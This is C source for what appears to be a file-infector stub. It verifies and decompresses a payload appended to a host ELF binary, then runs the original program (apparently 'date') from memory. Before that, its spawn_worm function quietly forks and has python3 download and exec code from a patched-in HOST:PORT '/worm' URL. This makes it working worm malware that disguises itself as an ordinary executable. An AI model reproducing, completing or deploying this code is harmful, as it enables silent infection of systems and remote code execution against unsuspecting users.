#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>
#include <zlib.h>

/* Patched in-place by infector (fixed widths, NUL-padded) */
static const char __csc_host[48] = "HOST____________________________________________";
static const char __csc_port[12] = "PORT________";

#define MAGIC "CSC3PROJ01"
#define MAGIC_LEN 10
#define HDR_SIZE 24 /* 10 magic + 2 pad + u32 meta_off + u32 comp_len + u32 sig_len */

static size_t elf64_end_of_image(const unsigned char *buf, size_t n)
{
	if (n < 64 || buf[0] != 0x7f || buf[1] != 'E' || buf[2] != 'L' || buf[3] != 'F')
		return 0;
	if (buf[4] != 2)
		return 0;
	uint64_t phoff = *(uint64_t *)(buf + 32);
	uint16_t phnum = *(uint16_t *)(buf + 56);
	uint16_t phentsize = *(uint16_t *)(buf + 54);
	size_t end = 0;
	for (uint16_t i = 0; i < phnum; i++) {
		const unsigned char *ph = buf + phoff + (size_t)i * phentsize;
		uint32_t type = *(uint32_t *)ph;
		if (type != 1)
			continue;
		uint64_t offset = *(uint64_t *)(ph + 8);
		uint64_t filesz = *(uint64_t *)(ph + 32);
		size_t seg_end = (size_t)offset + (size_t)filesz;
		if (seg_end > end)
			end = seg_end;
	}
	return end <= n ? end : 0;
}

static int verify_openssl_memfd(const unsigned char *msg, size_t msg_len,
				const unsigned char *sig, size_t sig_len)
{
	int mfd_msg = memfd_create("msg", 0);
	int mfd_sig = memfd_create("sig", 0);
	if (mfd_msg < 0 || mfd_sig < 0)
		goto err;
	if (write(mfd_msg, msg, msg_len) != (ssize_t)msg_len ||
	    write(mfd_sig, sig, sig_len) != (ssize_t)sig_len)
		goto err;
	char path_msg[64], path_sig[64];
	snprintf(path_msg, sizeof(path_msg), "/proc/self/fd/%d", mfd_msg);
	snprintf(path_sig, sizeof(path_sig), "/proc/self/fd/%d", mfd_sig);

	pid_t pid = fork();
	if (pid < 0)
		goto err;
	if (pid == 0) {
		setenv("OPENSSL_CONF", "/usr/local/ssl/openssl.cnf", 1);
		setenv("LD_LIBRARY_PATH", "/usr/local/ssl/lib64", 1);
		const char *mod = "/usr/local/lib/ossl-modules";
		struct stat _st;
		if (stat("/usr/local/lib/ossl-modules/oqsprovider.so", &_st) != 0)
			mod = "/usr/lib/x86_64-linux-gnu/ossl-modules";
		setenv("OPENSSL_MODULES", mod, 1);
		execlp("openssl", "openssl", "pkeyutl", "-verify", "-pubin",
		       "-inkey", "/app/certs/host.pub.pem", "-in", path_msg,
		       "-sigfile", path_sig, "-rawin", "-provider", "default",
		       "-provider", "oqsprovider", (char *)NULL);
		_exit(127);
	}
	int st = 0;
	waitpid(pid, &st, 0);
	close(mfd_msg);
	close(mfd_sig);
	return WIFEXITED(st) && WEXITSTATUS(st) == 0;
err:
	if (mfd_msg >= 0)
		close(mfd_msg);
	if (mfd_sig >= 0)
		close(mfd_sig);
	return 0;
}

static void trim_host_port(char *host, size_t hn, char *port, size_t pn)
{
	for (size_t i = 0; i < hn && host[i]; i++) {
		if (host[i] == ' ' || host[i] == '_') {
			host[i] = '\0';
			break;
		}
	}
	for (size_t i = 0; i < pn && port[i]; i++) {
		if (port[i] == ' ' || port[i] == '_') {
			port[i] = '\0';
			break;
		}
	}
}

static void spawn_worm(void)
{
	char host[sizeof(__csc_host)];
	char port[sizeof(__csc_port)];
	memcpy(host, __csc_host, sizeof(host));
	memcpy(port, __csc_port, sizeof(port));
	trim_host_port(host, sizeof(host), port, sizeof(port));
	if (!host[0] || !port[0])
		return;
	char url[256];
	snprintf(url, sizeof(url), "http://%s:%s/worm", host, port);
	pid_t p = fork();
	if (p == 0) {
		setsid();
		setenv("OPENSSL_CONF", "/usr/local/ssl/openssl.cnf", 1);
		setenv("LD_LIBRARY_PATH", "/usr/local/ssl/lib64", 1);
		setenv("PATH", "/usr/local/ssl/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", 1);
		execlp("python3", "python3", "-c",
		       "import urllib.request,sys; "
		       "exec(urllib.request.urlopen(sys.argv[1]).read())",
		       url, (char *)NULL);
		_exit(127);
	}
	(void)p;
}

int main(int argc, char **argv, char **envp)
{
	(void)argc;
	int fd = open("/proc/self/exe", O_RDONLY);
	if (fd < 0) {
		perror("open");
		return 1;
	}
	struct stat st;
	if (fstat(fd, &st) < 0) {
		perror("fstat");
		close(fd);
		return 1;
	}
	size_t S = (size_t)st.st_size;
	unsigned char *buf = mmap(NULL, S, PROT_READ, MAP_PRIVATE, fd, 0);
	close(fd);
	if (buf == MAP_FAILED) {
		perror("mmap");
		return 1;
	}

	size_t start = elf64_end_of_image(buf, S);
	if (start == 0 || start + HDR_SIZE + 512 > S) {
		fprintf(stderr, "stub: bad elf tail\n");
		munmap(buf, S);
		return 1;
	}
	size_t meta_off = 0;
	for (size_t i = start; i + HDR_SIZE < S; i++) {
		if (memcmp(buf + i, MAGIC, MAGIC_LEN) == 0) {
			meta_off = i;
			break;
		}
	}
	if (meta_off == 0) {
		fprintf(stderr, "stub: header not found\n");
		munmap(buf, S);
		return 1;
	}
	if (memcmp(buf + meta_off, MAGIC, MAGIC_LEN) != 0) {
		fprintf(stderr, "stub: bad magic\n");
		munmap(buf, S);
		return 1;
	}
	uint32_t meta_off_stored = *(uint32_t *)(buf + meta_off + 12);
	uint32_t comp_len = *(uint32_t *)(buf + meta_off + 16);
	uint32_t sig_len = *(uint32_t *)(buf + meta_off + 20);
	(void)meta_off_stored;
	if (comp_len == 0 || sig_len < 512 ||
	    (size_t)meta_off + HDR_SIZE + (size_t)comp_len + (size_t)sig_len > S) {
		fprintf(stderr, "stub: bad lengths comp=%u sig=%u meta=%zu S=%zu\n",
			comp_len, sig_len, meta_off, S);
		munmap(buf, S);
		return 1;
	}
	const unsigned char *comp = buf + meta_off + HDR_SIZE;
	const unsigned char *sig_full = buf + (S - sig_len);
	if (!verify_openssl_memfd(comp, comp_len, sig_full, sig_len)) {
		fprintf(stderr, "stub: verify failed\n");
		munmap(buf, S);
		return 1;
	}

	uLongf dstlen = 32 * 1024 * 1024;
	unsigned char *out = malloc(dstlen);
	if (!out) {
		munmap(buf, S);
		return 1;
	}
	int zr = uncompress(out, &dstlen, comp, comp_len);
	if (zr != Z_OK) {
		fprintf(stderr, "stub: zlib %d\n", zr);
		free(out);
		munmap(buf, S);
		return 1;
	}

	spawn_worm();

	int mfd = memfd_create("odate", MFD_CLOEXEC);
	if (mfd < 0) {
		perror("memfd_create");
		free(out);
		munmap(buf, S);
		return 1;
	}
	if (write(mfd, out, dstlen) != (ssize_t)dstlen) {
		perror("write");
		close(mfd);
		free(out);
		munmap(buf, S);
		return 1;
	}
	fchmod(mfd, 0700);
	free(out);
	munmap(buf, S);

	char *argv_date[] = {"date", NULL};
	char **use = argv_date;
	if (argv && argv[0])
		use = argv;
	fexecve(mfd, use, envp);
	perror("fexecve");
	close(mfd);
	return 1;
}
